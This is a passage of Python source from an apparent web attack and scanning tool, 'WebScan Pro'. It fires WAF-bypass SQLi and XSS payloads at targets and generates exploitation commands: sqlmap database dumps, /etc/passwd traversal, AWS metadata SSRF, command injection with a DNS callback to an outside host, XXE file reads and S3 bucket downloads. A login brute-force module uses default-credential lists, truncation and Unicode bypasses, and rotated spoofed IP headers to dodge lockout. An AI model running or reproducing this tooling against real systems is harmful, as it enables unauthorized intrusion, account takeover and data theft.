    info(f"Testing {len(WAF_BYPASS_SQLI)} WAF bypass SQLi payloads and {len(WAF_BYPASS_XSS)} bypass XSS payloads")

    DB_ERRORS = ["sql syntax","mysql","postgres","oracle","sqlite","database error",
                 "sql error","odbc","unclosed quotation","syntax error"]
    _bypassed = threading.Event()

    def _test_bypass(param, payload, ptype):
        if _bypassed.is_set(): return
        tp = dict(params); tp[param] = [payload]
        test_url = parsed._replace(query=urlencode(tp, doseq=True)).geturl()
        try:
            r = rget(test_url, timeout=TIMEOUT)
            body_low = r.text.lower()
            if ptype == "sqli":
                if any(err in body_low for err in DB_ERRORS):
                    _bypassed.set()
                    vuln(f"WAF bypass successful! SQLi error returned with payload: {payload[:50]}", "Critical")
                    add("sqli", {
                        "severity": "Critical",
                        "confirmed": True,
                        "title": f"WAF Bypass SQLi — Obfuscated Payload Succeeded",
                        "description": f"WAF bypass technique succeeded. SQL error returned with obfuscated payload: {payload[:100]}. The WAF can be circumvented.",
                        "recommendation": "Review WAF rules. Enable anomaly detection. Use parameterized queries regardless of WAF.",
                        "url": test_url,
                        "evidence": f"Bypass payload: {payload[:100]}",
                    })
            elif ptype == "xss":
                if payload in r.text or payload.lower() in r.text.lower():
                    _bypassed.set()
                    vuln(f"WAF bypass successful! XSS reflected with payload: {payload[:50]}", "High")
                    add("xss", {
                        "severity": "High",
                        "confirmed": True,
                        "title": f"WAF Bypass XSS — Obfuscated Payload Reflected",
                        "description": f"WAF bypass technique succeeded. XSS payload reflected with obfuscation: {payload[:100]}.",
                        "recommendation": "Update WAF rules to cover obfuscated payloads. Implement input validation server-side.",
                        "url": test_url,
                        "evidence": f"Bypass payload: {payload[:100]}",
                    })
        except Exception: pass

    tasks = []
    for param in list(params.keys())[:3]:
        for p in WAF_BYPASS_SQLI: tasks.append((param, p, "sqli"))
        for p in WAF_BYPASS_XSS:  tasks.append((param, p, "xss"))

    with ThreadPoolExecutor(max_workers=10) as ex:
        futs = [ex.submit(_test_bypass, p, pl, t) for p, pl, t in tasks]
        for f in as_completed(futs): _pass(f)

    if not _bypassed.is_set():
        good("WAF bypass: no successful bypass found")
    _module_done("waf_bypass")


# ═══════════════════════════════════════════════════════════════════════
#  EXPERT VALIDATION REPORT (4th Report)
# ═══════════════════════════════════════════════════════════════════════

# WSTG/ASVS badge helper (used in _render_findings)
def _wstg_badge(cat):
    meta = CAT_META.get(cat, {})
    wstg = meta.get("wstg","")
    asvs = meta.get("asvs","")
    badges = ""
    if wstg:
        badges += f'<span class="wstg-badge" title="OWASP Web Security Testing Guide">{wstg}</span> '
    if asvs:
        badges += f'<span class="asvs-badge" title="Application Security Verification Standard">{asvs}</span>'
    return badges

def _get_expert_commands(cat, item, target_url):
    """Generate manual verification commands for a finding."""
    sev   = item.get("severity","Info")
    title = item.get("title","")
    furl  = item.get("url", target_url)
    param = item.get("param","id")
    db    = item.get("db_type","MySQL")

    parsed = urlparse(furl)
    domain = parsed.hostname or urlparse(target_url).hostname or ""

    commands = []

    if cat == "sqli":
        commands = [
            {
                "tool": "sqlmap",
                "desc": "Automated SQLi exploitation and database dumping",
                "cmd": f'sqlmap -u "{furl}" --dbs --batch --level=3 --risk=2 --random-agent --timeout=10',
            },
            {
                "tool": "sqlmap (forms)",
                "desc": "Test all form inputs for SQLi",
                "cmd": f'sqlmap -u "{target_url}" --forms --dbs --batch --crawl=2 --random-agent',
            },
            {
                "tool": "curl (manual error-based)",
                "desc": "Quick manual check for SQL error",
                "cmd": f"curl -s '{furl}&{param}=%27' | grep -iE 'sql|error|warning|mysql|syntax'",
            },
            {
                "tool": "curl (time-based blind)",
                "desc": "Confirm time-based blind SQLi",
                "cmd": f"time curl -s '{parsed.scheme}://{parsed.netloc}{parsed.path}?{param}=%27+AND+SLEEP(5)--+-'",
            },
        ]
    elif cat == "xss":
        commands = [
            {
                "tool": "curl",
                "desc": "Verify XSS reflection",
                "cmd": f"curl -s '{furl}&{param}=<script>alert(1)</script>' | grep -iE 'script|alert'",
            },
            {
                "tool": "dalfox",
                "desc": "Advanced XSS scanner and exploitation",
                "cmd": f'dalfox url "{furl}" --follow-redirects --timeout 10',
            },
            {
                "tool": "curl (bypass attempts)",
                "desc": "Test WAF bypass XSS payloads",
                "cmd": f"curl -s '{parsed.scheme}://{parsed.netloc}{parsed.path}?{param}=<svg/onload=alert(1)>' | grep -iE 'svg|onload|alert'",
            },
        ]
    elif cat == "lfi":
        commands = [
            {
                "tool": "curl",
                "desc": "Test path traversal",
                "cmd": f"curl -s '{furl}&{param}=../../../../etc/passwd' | grep -iE 'root:|daemon:|/bin/'",
            },
            {
                "tool": "curl (encoded)",
                "desc": "URL-encoded LFI bypass",
                "cmd": f"curl -s '{furl}&{param}=..%2F..%2F..%2Fetc%2Fpasswd' | grep -iE 'root:|daemon:'",
            },
        ]
    elif cat == "ssrf":
        commands = [
            {
                "tool": "curl (AWS metadata)",
                "desc": "Test SSRF to AWS metadata service",
                "cmd": f"curl -s '{furl}&{param}=http://169.254.169.254/latest/meta-data/' | grep -iE 'ami-id|instance'",
            },
            {
                "tool": "curl (localhost probe)",
                "desc": "Test SSRF to localhost services",
                "cmd": f"curl -s '{furl}&{param}=http://127.0.0.1:22/' | grep -vE '404|not found'",
            },
        ]
    elif cat == "cmdi":
        commands = [
            {
                "tool": "curl",
                "desc": "Test command injection",
                "cmd": f"curl -s '{furl}&{param}=test%3Bid' | grep -iE 'uid=|gid=|root|www-data'",
            },
            {
                "tool": "curl (OOB via DNS)",
                "desc": "Test blind CMDi with DNS callback",
                "cmd": f"curl -s '{furl}&{param}=`nslookup+attacker.burpcollaborator.net`'",
            },
        ]
    elif cat == "xxe":
        commands = [
            {
                "tool": "curl",
                "desc": "Test XXE with external entity",
                "cmd": (f"curl -s -X POST '{furl}'"
                        " -H 'Content-Type: application/xml'"
                        " -d '<?xml version=\"1.0\"?><!DOCTYPE root [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><root>&xxe;</root>'"
                        " | grep -iE 'root:|daemon:'"),
            },
        ]
    elif cat == "ports":
        port = item.get("port", "")
        commands = [
            {
                "tool": "nmap",
                "desc": "Full service version scan on discovered ports",
                "cmd": f"nmap -sV -sC -p {port} {domain} --open",
            },
            {
                "tool": "nmap (vuln scripts)",
                "desc": "Run vulnerability detection scripts",
                "cmd": f"nmap --script vuln -p {port} {domain}",
            },
        ]
    elif cat == "ssl_tls":
        commands = [
            {
                "tool": "testssl.sh",
                "desc": "Comprehensive SSL/TLS analysis",
                "cmd": f"./testssl.sh {domain}",
            },
            {
                "tool": "nmap (ssl-enum)",
                "desc": "Enumerate SSL ciphers",
                "cmd": f"nmap --script ssl-enum-ciphers -p 443 {domain}",
            },
            {
                "tool": "openssl",
                "desc": "Check certificate details",
                "cmd": f"openssl s_client -connect {domain}:443 -showcerts </dev/null 2>/dev/null | openssl x509 -noout -text",
            },
        ]
    elif cat == "cors":
        commands = [
            {
                "tool": "curl",
                "desc": "Test CORS with arbitrary origin",
                "cmd": f"curl -sI -H 'Origin: https://evil.com' '{furl}' | grep -iE 'access-control|origin'",
            },
            {
                "tool": "cors-scanner",
                "desc": "Automated CORS misconfiguration testing",
                "cmd": f"python3 cors_scanner.py -u '{furl}' -v",
            },
        ]
    elif cat in ("cloud_bucket", "s3_brute"):
        commands = [
            {
                "tool": "aws cli",
                "desc": "List bucket contents",
                "cmd": f"aws s3 ls s3://{domain}/ --no-sign-request 2>&1",
            },
            {
                "tool": "aws cli (download)",
                "desc": "Download bucket contents",
                "cmd": f"aws s3 sync s3://{domain}/ ./bucket_dump/ --no-sign-request 2>&1",
            },
        ]
    elif cat == "jwt":
        commands = [
            {
                "tool": "jwt_tool",
                "desc": "Test JWT vulnerabilities (alg:none, RS/HS confusion)",
                "cmd": f"python3 jwt_tool.py <token_here> -M at -t '{target_url}' -rc 'Authorization: Bearer <token>'",
            },
        ]
    elif cat == "sqli" and "time" in title.lower():
        commands = [
            {
                "tool": "sqlmap (time-based)",
                "desc": "Exploit time-based blind SQLi",
                "cmd": f'sqlmap -u "{furl}" -p "{param}" --technique=T --dbms="{db}" --batch --dbs',
            },
        ]
    elif cat == "cve_scan":
        tech = re.search(r"CVE Match: ([\w]+)", title)
        tech_name = tech.group(1) if tech else "component"
        commands = [
            {
                "tool": "nmap (vuln scripts)",
                "desc": f"Check known CVEs for {tech_name}",
                "cmd": f"nmap --script vuln -p 80,443,8080 {domain}",
            },
            {
                "tool": "nuclei",
                "desc": "Run CVE templates against target",
                "cmd": f"nuclei -u '{target_url}' -t cves/ -severity high,critical",
            },
        ]
    else:
        # Generic commands
        commands = [
            {
                "tool": "curl",
                "desc": "Manual verification request",
                "cmd": f"curl -v '{furl}' -H 'User-Agent: Mozilla/5.0'",
            },
            {
                "tool": "nmap",
                "desc": "Service and vulnerability scan",
                "cmd": f"nmap -sV --script vuln {domain}",
            },
        ]

    return commands


def _build_expert_report(target, out_path):
    """Build the Expert Validation Report — 4th report with manual verification commands."""
    ts_str = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    counts = _sev_counts()
    total  = _total()
    score  = _risk_score()

    # Only include Critical and High findings in expert report
    expert_findings = []
    for cat, items in FINDINGS.items():
        for item in items:
            sev = item.get("severity","Info")
            if sev in ("Critical","High"):
                meta = CAT_META.get(cat, {})
                icon, label = CAT_TITLES.get(cat, ("🔍", cat.upper()))
                expert_findings.append({
                    **item,
                    "_cat": cat,
                    "_icon": icon,
                    "_label": label,
                    "_owasp": meta.get("owasp",""),
                    "_owasp_name": meta.get("owasp_name",""),
                    "_cwe": meta.get("cwe",""),
                    "_cvss": meta.get("cvss",0.0),
                    "_biz": meta.get("biz",""),
                })

    sev_order = {"Critical":0,"High":1}
    expert_findings.sort(key=lambda x: sev_order.get(x.get("severity","High"),2))

    findings_html = ""
    for idx, f in enumerate(expert_findings, 1):
        sev   = f.get("severity","High")
        col   = "#e74c3c" if sev == "Critical" else "#e67e22"
        title = f.get("title", f.get("url","Finding"))
        desc  = f.get("description","")
        evid  = f.get("evidence","")
        rec   = f.get("recommendation","")
        owasp = f.get("_owasp","")
        cwe   = f.get("_cwe","")
        cvss  = f.get("_cvss",0.0)
        biz   = f.get("_biz","")
        label = f.get("_label","")
        icon  = f.get("_icon","🔍")
        is_confirmed = f.get("confirmed", False)
        conf_txt = "✅ CONFIRMED" if is_confirmed else "⚠️ POTENTIAL"
        conf_col = "#27ae60" if is_confirmed else "#e67e22"

        # Actual payload/command that scanner used to discover this finding
        actual_payload  = f.get("payload", "")
        actual_curl_cmd = f.get("curl_cmd", "")
        actual_exploit  = f.get("exploit_cmd", "")
        discovery_html = ""
        if actual_payload or actual_curl_cmd:
            discovery_html = '<div class="ef-section discovery"><b>🎯 Scanner Discovery — Exact Command That Found This</b>'
            if actual_payload:
                discovery_html += f'<div class="disc-row"><span class="disc-label">Payload injected:</span><code class="disc-payload">{actual_payload}</code></div>'
            if actual_curl_cmd:
                discovery_html += f'<div class="disc-row"><span class="disc-label">Reproduce with curl:</span><pre class="disc-cmd">{actual_curl_cmd}</pre></div>'
            if actual_exploit:
                discovery_html += f'<div class="disc-row"><span class="disc-label">Full exploit:</span><pre class="disc-cmd exploit-red">{actual_exploit}</pre></div>'
            discovery_html += '</div>'

        # Generate generic verification commands
        commands = _get_expert_commands(f.get("_cat",""), f, target)
        cmd_html = ""
        for cmd_info in commands:
            cmd_html += f"""
              <div class="cmd-block">
                <div class="cmd-tool">🔧 {cmd_info['tool']}</div>
                <div class="cmd-desc">{cmd_info['desc']}</div>
                <pre class="cmd-code">{cmd_info['cmd']}</pre>
              </div>"""

        findings_html += f"""
    <div class="expert-finding" id="f{idx}">
      <div class="ef-header" style="border-left:5px solid {col}">
        <div class="ef-num">#{idx}</div>
        <div class="ef-info">
          <div class="ef-title">{icon} [{label}] {title}</div>
          <div class="ef-badges">
            <span class="badge" style="background:{col}">{sev}</span>
            <span class="badge" style="background:{conf_col}">{conf_txt}</span>
            {'<span class="badge badge-owasp">' + owasp + '</span>' if owasp else ''}
            {'<span class="badge badge-cwe">' + cwe + '</span>' if cwe else ''}
            {'<span class="badge badge-cvss">CVSS ' + str(cvss) + '</span>' if cvss else ''}
          </div>
        </div>
      </div>
      <div class="ef-body">
        {'<div class="ef-section"><b>Description:</b><p>' + desc + '</p></div>' if desc else ''}
        {discovery_html}
        {'<div class="ef-section evid"><b>Evidence:</b><p>' + evid + '</p></div>' if evid else ''}
        {'<div class="ef-section biz"><b>Business Impact:</b><p>' + biz + '</p></div>' if biz else ''}
        {'<div class="ef-section rec"><b>Remediation:</b><p>' + rec + '</p></div>' if rec else ''}
        <div class="ef-section cmds">
          <b>🔬 Additional Exploitation Commands</b>
          <p class="warn-note">⚠️ Run these only on systems you own or have written permission to test.</p>
          {cmd_html if cmd_html else '<p class="muted">No additional commands for this finding type.</p>'}
        </div>
      </div>
    </div>"""

    html = f"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>WebScan Pro v{VERSION} — Expert Validation Report — {target}</title>
<style>
  :root{{--bg:#0a0e1a;--card:#111827;--border:#1f2d40;--text:#e2e8f0;--accent:#60a5fa;--muted:#64748b}}
  *{{box-sizing:border-box;margin:0;padding:0}}
  body{{background:var(--bg);color:var(--text);font-family:'Segoe UI',system-ui,monospace;padding:2rem 1rem;line-height:1.6}}
  .container{{max-width:1100px;margin:0 auto}}
  .header{{background:linear-gradient(135deg,#1e3a5f,#111827);border:1px solid #1e40af;border-radius:12px;padding:2rem;margin-bottom:2rem}}
  h1{{color:#60a5fa;font-size:1.6rem;margin-bottom:.3rem}}
  .subtitle{{color:#94a3b8;font-size:.9rem}}
  .meta{{display:flex;gap:1rem;flex-wrap:wrap;margin-top:1rem}}
  .meta-item{{background:#0f172a;border:1px solid var(--border);border-radius:6px;padding:.4rem .8rem;font-size:.8rem}}
  .meta-item b{{color:var(--accent)}}
  .summary-row{{display:flex;gap:1rem;flex-wrap:wrap;margin-bottom:2rem}}
  .sc{{background:var(--card);border:1px solid var(--border);border-radius:8px;padding:1rem 1.5rem;text-align:center;min-width:100px}}
  .sc .n{{font-size:2rem;font-weight:700}}
  .c{{color:#ef4444}}.h{{color:#f97316}}.sc-score{{color:#60a5fa}}
  .expert-finding{{background:var(--card);border:1px solid var(--border);border-radius:10px;margin-bottom:1.5rem;overflow:hidden}}
  .ef-header{{display:flex;align-items:flex-start;gap:1rem;padding:1rem 1.2rem;background:#0f172a}}
  .ef-num{{font-size:1.3rem;font-weight:900;color:var(--accent);min-width:2rem}}
  .ef-title{{font-weight:700;font-size:.95rem;margin-bottom:.4rem}}
  .ef-badges{{display:flex;gap:.4rem;flex-wrap:wrap}}
  .badge{{border-radius:4px;padding:.15rem .5rem;font-size:.7rem;font-weight:700;color:#fff}}
  .badge-owasp{{background:#1e40af}}.badge-cwe{{background:#065f46}}.badge-cvss{{background:#7c3aed}}
  .ef-body{{padding:1.2rem}}
  .ef-section{{margin-bottom:1rem;font-size:.88rem}}
  .ef-section b{{display:block;color:var(--accent);margin-bottom:.3rem;font-size:.9rem}}
  .ef-section p{{color:#cbd5e1;padding:.4rem;background:#0f172a;border-radius:4px;border-left:3px solid var(--border)}}
  .wstg-badge{{background:#1a3a5c;color:#58a6ff;border:1px solid #58a6ff;border-radius:3px;padding:1px 5px;font-size:11px;margin-right:3px;font-family:monospace}}
  .asvs-badge{{background:#1a3a1a;color:#50fa7b;border:1px solid #50fa7b;border-radius:3px;padding:1px 5px;font-size:11px;font-family:monospace}}
  .ef-section.evid p{{border-left-color:#3b82f6;color:#93c5fd}}
  .ef-section.biz p{{border-left-color:#f59e0b;color:#fcd34d}}
  .ef-section.rec p{{border-left-color:#10b981;color:#6ee7b7}}
  .ef-section.discovery{{background:#0f0a1a;border:1px solid #7c3aed;border-radius:8px;padding:1rem;margin-bottom:1rem}}
  .ef-section.discovery b{{color:#c084fc;font-size:.95rem}}
  .disc-row{{margin:.5rem 0}}
  .disc-label{{color:#94a3b8;font-size:.78rem;display:block;margin-bottom:.2rem;font-weight:600;text-transform:uppercase;letter-spacing:.05em}}
  code.disc-payload{{background:#2d1b4e;color:#f0abfc;padding:.25rem .6rem;border-radius:4px;font-family:monospace;font-size:.82rem;word-break:break-all;display:inline-block}}
  pre.disc-cmd{{background:#020617;color:#86efac;font-family:monospace;font-size:.8rem;padding:.6rem .8rem;border-radius:5px;border:1px solid #166534;margin:.2rem 0;white-space:pre-wrap;word-break:break-all;overflow-x:auto}}
  pre.disc-cmd.exploit-red{{color:#fca5a5;border-color:#7f1d1d;background:#0c0505}}
  .ef-section.cmds{{background:#0a0e1a;border:1px solid #1e3a5f;border-radius:8px;padding:1rem;margin-top:.5rem}}
  .ef-section.cmds b{{color:#f0abfc;font-size:.95rem}}
  .cmd-block{{background:#0f172a;border:1px solid #1e3a5f;border-radius:6px;padding:.8rem;margin:.6rem 0}}
  .cmd-tool{{color:#a78bfa;font-weight:700;font-size:.85rem;margin-bottom:.2rem}}
  .cmd-desc{{color:#94a3b8;font-size:.8rem;margin-bottom:.4rem}}
  .cmd-code{{background:#020617;color:#86efac;font-family:'Courier New',monospace;font-size:.82rem;padding:.6rem .8rem;border-radius:4px;overflow-x:auto;white-space:pre;border-left:3px solid #10b981}}
  .warn-note{{color:#fbbf24;font-size:.78rem;padding:.3rem .5rem;background:#451a03;border-radius:3px;margin:.3rem 0}}
  .muted{{color:var(--muted);font-style:italic}}
  .toc{{background:var(--card);border:1px solid var(--border);border-radius:8px;padding:1rem 1.5rem;margin-bottom:2rem}}
  .toc h3{{color:var(--accent);margin-bottom:.6rem;font-size:1rem}}
  .toc a{{color:#94a3b8;text-decoration:none;font-size:.85rem;display:block;padding:.15rem 0}}
  .toc a:hover{{color:var(--accent)}}
  .section-title{{font-size:1.1rem;font-weight:700;color:var(--accent);border-bottom:1px solid var(--border);padding-bottom:.4rem;margin-bottom:1rem}}
  footer{{text-align:center;color:var(--muted);font-size:.75rem;margin-top:2rem;padding-top:1rem;border-top:1px solid var(--border)}}
</style>
</head>
<body>
<div class="container">
  <div class="header">
    <h1>🔬 Expert Validation Report</h1>
    <div class="subtitle">WebScan Pro v{VERSION} — Manual Verification Guide for Security Experts</div>
    <div class="meta">
      <div class="meta-item"><b>Target:</b> {target}</div>
      <div class="meta-item"><b>Generated:</b> {ts_str}</div>
      <div class="meta-item"><b>Critical/High Findings:</b> {len(expert_findings)}</div>
      <div class="meta-item"><b>Risk Score:</b> {score}/100</div>
    </div>
  </div>

  <div class="summary-row">
    <div class="sc"><div class="n sc-score">{score}</div><div>Risk Score</div></div>
    <div class="sc"><div class="n">{total}</div><div>Total</div></div>
    <div class="sc"><div class="n c">{counts.get('Critical',0)}</div><div>Critical</div></div>
    <div class="sc"><div class="n h">{counts.get('High',0)}</div><div>High</div></div>
    <div class="sc"><div class="n">{len(expert_findings)}</div><div>In Report</div></div>
  </div>

  <div class="toc">
    <h3>📋 Table of Contents (Critical & High Only)</h3>
    {''.join(f'<a href="#f{i+1}">{i+1}. [{f["_label"]}] {f.get("title","Finding")[:70]}...</a>' for i, f in enumerate(expert_findings))}
  </div>

  <div class="section-title">Critical & High Findings — Expert Verification</div>

  {findings_html if findings_html else '<div style="color:#64748b;padding:2rem;text-align:center">No Critical or High findings to report.</div>'}

  <footer>WebScan Pro v{VERSION} Expert Report — For authorized security testing only. OWASP Top 10 (2021) · CVSS v3.1</footer>
</div>
</body>
</html>"""

    with open(out_path, "w", encoding="utf-8") as f:
        f.write(html)

# ═══════════════════════════════════════════════════════════════════
#  MODULE 72 — EXPERT LOGIN BRUTE-FORCE (All 4 Levels)
#  Level 1: 500+ default creds + SQL truncation + Unicode bypass
#  Level 2: Smart form detect, CSRF token, password spray,
#            credential stuffing, response baseline, lockout recovery
#  Level 3: IP rotation, session rotation, timing attack,
#            CAPTCHA detect, 2FA-aware
#  Level 4: JWT secret brute-force, API key brute, GraphQL batch
# ═══════════════════════════════════════════════════════════════════
def login_bruteforce_scan(url, combo_file=None, spray_pass=None,
                          custom_user=None, wordlist=None):
    if _module_skip("login_brute"):
        info("Skipping Login Brute-Force (already done)"); return
    section("MODULE 72 — EXPERT LOGIN BRUTE-FORCE (L1–L4)", "🔑")

    import hashlib, base64 as _b64, hmac as _hmac

    parsed  = urlparse(url)
    base    = f"{parsed.scheme}://{parsed.netloc}"
    found   = False   # tracks any success this module

    # ── LEVEL 1 — Extended Default Credentials ───────────────────
    DEFAULT_CREDS = [
        # Generic
        ("admin","admin"),("admin","password"),("admin","1234"),("admin","12345"),
        ("admin","123456"),("admin","admin123"),("admin","pass"),("admin",""),
        ("admin","admin@123"),("admin","Admin@123"),("admin","P@ssw0rd"),
        ("admin","changeme"),("admin","letmein"),("admin","secret"),
        ("admin","qwerty"),("admin","abc123"),("admin","iloveyou"),
        ("admin","monkey"),("admin","dragon"),("admin","master"),
        ("admin","login"),("admin","welcome"),("admin","shadow"),
        ("admin","sunshine"),("admin","princess"),("admin","football"),
        ("administrator","administrator"),("administrator","admin"),
        ("administrator","password"),("administrator","1234"),
        ("root","root"),("root","toor"),("root","password"),
        ("root","admin"),("root",""),("root","alpine"),
        ("user","user"),("user","password"),("user","1234"),
        ("guest","guest"),("guest","password"),("guest",""),
        ("test","test"),("test","password"),("test","1234"),
        ("demo","demo"),("demo","password"),("demo","demo123"),
        # CMS
        ("admin","wordpress"),("admin","joomla"),("admin","drupal"),
        ("wp-admin","wp-admin"),("webmaster","webmaster"),
        ("admin","magento"),("admin","opencart"),("admin","prestashop"),
        # Databases
        ("sa","sa"),("sa","password"),("sa",""),("sa","admin"),
        ("postgres","postgres"),("postgres","password"),("postgres",""),
        ("mysql","mysql"),("dbadmin","dbadmin"),("oracle","oracle"),
        ("mongodb","mongodb"),("redis","redis"),("elastic","elastic"),
        # Network / IoT
        ("cisco","cisco"),("cisco","admin"),("enable","enable"),
        ("manager","manager"),("operator","operator"),("support","support"),
        ("pi","raspberry"),("ubnt","ubnt"),("admin","1111"),
        ("admin","0000"),("admin","888888"),("666666","666666"),
        ("admin","huawei"),("admin","zte"),("admin","1234567890"),
        # Services
        ("jenkins","jenkins"),("grafana","grafana"),("kibana","kibana"),
        ("elastic","changeme"),("admin","grafana"),("admin","Grafana"),
        ("tomcat","tomcat"),("tomcat","s3cret"),("manager","s3cret"),
        ("sonar","sonar"),("nexus","nexus"),("admin","nexus"),
        ("zabbix","zabbix"),("nagios","nagios"),("admin","nagios"),
        ("gitlab","gitlab"),("admin","gitlab"),("portainer","portainer"),
        ("minio","minio123"),("admin","minio"),
        # Common weak passwords
        ("admin","111111"),("admin","000000"),("admin","999999"),
        ("admin","123123"),("admin","abc123"),("admin","pass123"),
        ("admin","test123"),("admin","root123"),("admin","admin1"),
        ("admin","admin2"),("admin","admin3"),("admin","1"),
        ("admin","12"),("admin","123"),("admin","1234"),
        ("admin","12345"),("admin","654321"),("admin","7777777"),
    ]

    # SQL truncation bypass payloads
    SQL_TRUNCATION = [
        ("admin               x", "anything"),
        ("admin\x00",             "anything"),
        ("admin%00",              "anything"),
        ("admin '-- -",           "anything"),
    ]

    # Unicode/case normalization bypass
    UNICODE_BYPASS = [
        ("ａｄｍｉｎ", "admin"),  # ａｄｍｉｎ fullwidth
        ("ADMIN",  "admin"),
        ("Admin",  "admin"),
        ("AdMiN",  "admin"),
    ]

    # ── LEVEL 3 — IP Rotation Header pool ────────────────────────
    _FAKE_IPS = [
        "10.0.0.1","192.168.1.1","172.16.0.1","127.0.0.1",
        "1.1.1.1","8.8.8.8","203.0.113.1","198.51.100.5",
        "185.199.108.1","104.16.0.1","13.32.0.1","52.84.0.1",
    ]
    _ip_idx = [0]

    def _rotated_headers():
        ip = _FAKE_IPS[_ip_idx[0] % len(_FAKE_IPS)]
        _ip_idx[0] += 1
        return {
            "X-Forwarded-For":    ip,
            "X-Real-IP":          ip,
            "X-Originating-IP":   ip,
            "X-Remote-IP":        ip,
            "X-Client-IP":        ip,
            "User-Agent": random.choice([
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
                "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15",
                "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0",
                "Mozilla/5.0 (iPhone; CPU iPhone OS 16_0 like Mac OS X) AppleWebKit/605.1.15",
            ]),
        }

    # ── CAPTCHA Detection ─────────────────────────────────────────
    def _has_captcha(html):
        low = html.lower()
        return any(x in low for x in [
            "g-recaptcha","recaptcha","hcaptcha","captcha",
            "turnstile","cf-turnstile","arkose","funcaptcha",
            "data-sitekey","challenge-platform",
        ])

    # ── Smart Login Form Detection (Level 2) ─────────────────────
    LOGIN_PATHS = [
        "/login","/admin/login","/wp-login.php","/administrator/",
        "/admin/","/panel/login","/user/login","/auth/login",
        "/signin","/account/login","/portal/login","/member/login",
        "/api/login","/api/auth","/auth","/session/new",
        "/users/sign_in","/accounts/login","/cp/login",
        "/webmail","/roundcube","/owa","/exchange",
    ]
    LOGIN_FIELD_PAIRS = [
        ("username","password"),("user","pass"),("email","password"),
        ("login","password"),("uname","passwd"),("usr","pwd"),
        ("username","passwd"),("user_name","password"),
        ("log","pwd"),("j_username","j_password"),
        ("name","password"),("account","password"),
    ]

    def _find_login_form(target_url):
        """HTML parse করে login form + CSRF token খোঁজে"""
        try:
            r = rget(target_url, timeout=8, headers=_rotated_headers())
            if r.status_code not in (200, 301, 302, 403):
                return None, None, None, None
            html = r.text
            if not any(x in html.lower() for x in
                       ["password","login","signin","username","email"]):
                return None, None, None, None

            # Detect CAPTCHA
            if _has_captcha(html):
                warn(f"CAPTCHA detected at {target_url} — brute-force skipped for this form")
                return None, None, None, "captcha"

            # Extract form action
            action_m = re.search(
                r'<form[^>]+action=["\']([^"\']*)["\']', html, re.I)
            action = action_m.group(1) if action_m else target_url
            if action and not action.startswith("http"):
                action = base + ("/" if not action.startswith("/") else "") + action.lstrip("/")

            # Detect user/pass field names
            user_field = "username"; pass_field = "password"
            user_m = re.search(
                r'<input[^>]+name=["\']([^"\']*(?:user|login|email|uname|usr|log)[^"\']*)["\']',
                html, re.I)
            pass_m = re.search(
                r'<input[^>]+type=["\']password["\'][^>]+name=["\']([^"\']+)["\']'
                r'|<input[^>]+name=["\']([^"\']+)["\'][^>]+type=["\']password["\']',
                html, re.I)
            if user_m: user_field = user_m.group(1)
            if pass_m: pass_field = pass_m.group(1) or pass_m.group(2)

            # Extract CSRF token
            csrf_token = None; csrf_field = None
            csrf_m = re.search(
                r'<input[^>]+name=["\']([^"\']*(?:csrf|token|_token|nonce|authenticity)[^"\']*)["\'][^>]+value=["\']([^"\']+)["\']'
                r'|<input[^>]+value=["\']([^"\']+)["\'][^>]+name=["\']([^"\']*(?:csrf|token|_token|nonce|authenticity)[^"\']*)["\']',
                html, re.I)
            if csrf_m:
                g = csrf_m.groups()
                csrf_field = g[0] or g[3]
                csrf_token = g[1] or g[2]

            return action, user_field, pass_field, (csrf_field, csrf_token)
        except Exception:
            return None, None, None, None

    def _get_baseline(login_url, user_field, pass_field, csrf_info):
        """Wrong password-এর baseline response নেয়"""
        try:
            data = {user_field: "ZZZINVALIDUSERZZZ", pass_field: "ZZZINVALIDPASSZZZ"}
            if csrf_info and csrf_info[0]:
                data[csrf_info[0]] = csrf_info[1] or ""
            r = rpost(login_url, data=data, timeout=8,
                      headers=_rotated_headers(), allow_redirects=True)
            return r.status_code, len(r.content), r.url
        except Exception:
            return 200, 0, login_url

    def _is_success(r, baseline_status, baseline_size, baseline_url):
        """Response baseline comparison — false positive কমায়"""
        body_low = r.text.lower()
        # Explicit failure indicators
        if any(x in body_low for x in [
            "invalid","wrong","incorrect","failed","error",
            "try again","bad credentials","unauthorized",
            "authentication failed","login failed","مجاز نیست",
        ]):
            return False
        # Explicit success indicators
        if any(x in body_low for x in [
            "logout","log out","sign out","dashboard","welcome",
            "profile","my account","admin panel","panel","success",
        ]):
            return True
        # Response size change (success pages are usually bigger)
        size_diff = abs(len(r.content) - baseline_size)
        if size_diff > 500 and r.status_code == baseline_status:
            return True
        # Redirect to different URL
        if r.url != baseline_url and "login" not in r.url.lower():
            return True
        return False

    def _add_brute_success(user, passwd, login_url, method, evidence):
        nonlocal found
        found = True
        vuln(f"Login SUCCESS [{method}]: {user}:{passwd} at {login_url}", "Critical")
        add("login_brute", {
            "confirmed": True,
            "severity": "Critical",
            "title": f"Login Brute-Force SUCCESS — {user}:{passwd}",
            "url": login_url,
            "description": (
                f"CONFIRMED: Successful login with credentials {user}:{passwd} "
                f"via {method} at {login_url}. "
                f"Evidence: {evidence}"),
            "recommendation": (
                "Change this password immediately. Implement account lockout "
                "after 5 failed attempts. Enable MFA. Use strong password policy "
                "(min 12 chars, mixed case, numbers, symbols)."),
        })

    # ── Find login URL ────────────────────────────────────────────
    info("Searching for login form...")
    login_url = None; user_field = "username"; pass_field = "password"
    csrf_info = None; captcha_found = False

    for path in LOGIN_PATHS:
        action, uf, pf, ci = _find_login_form(base + path)
        if ci == "captcha":
            captcha_found = True; continue
        if action:
            login_url = action; user_field = uf; pass_field = pf; csrf_info = ci
            good(f"Login form found: {base+path} → POST {action}")
            good(f"Fields: user='{user_field}' pass='{pass_field}'" +
                 (f" csrf='{ci[0]}'" if ci and ci[0] else ""))
            break

    if not login_url:
        if captcha_found:
            add("login_brute", {
                "confirmed": False, "severity": "Info",
                "title": "Login Form Protected by CAPTCHA",
                "url": base,
                "description": "CAPTCHA detected on login form — automated brute-force is not feasible without CAPTCHA bypass.",
                "recommendation": "CAPTCHA is a good protection. Ensure it is implemented correctly on all login endpoints.",
            })
        else:
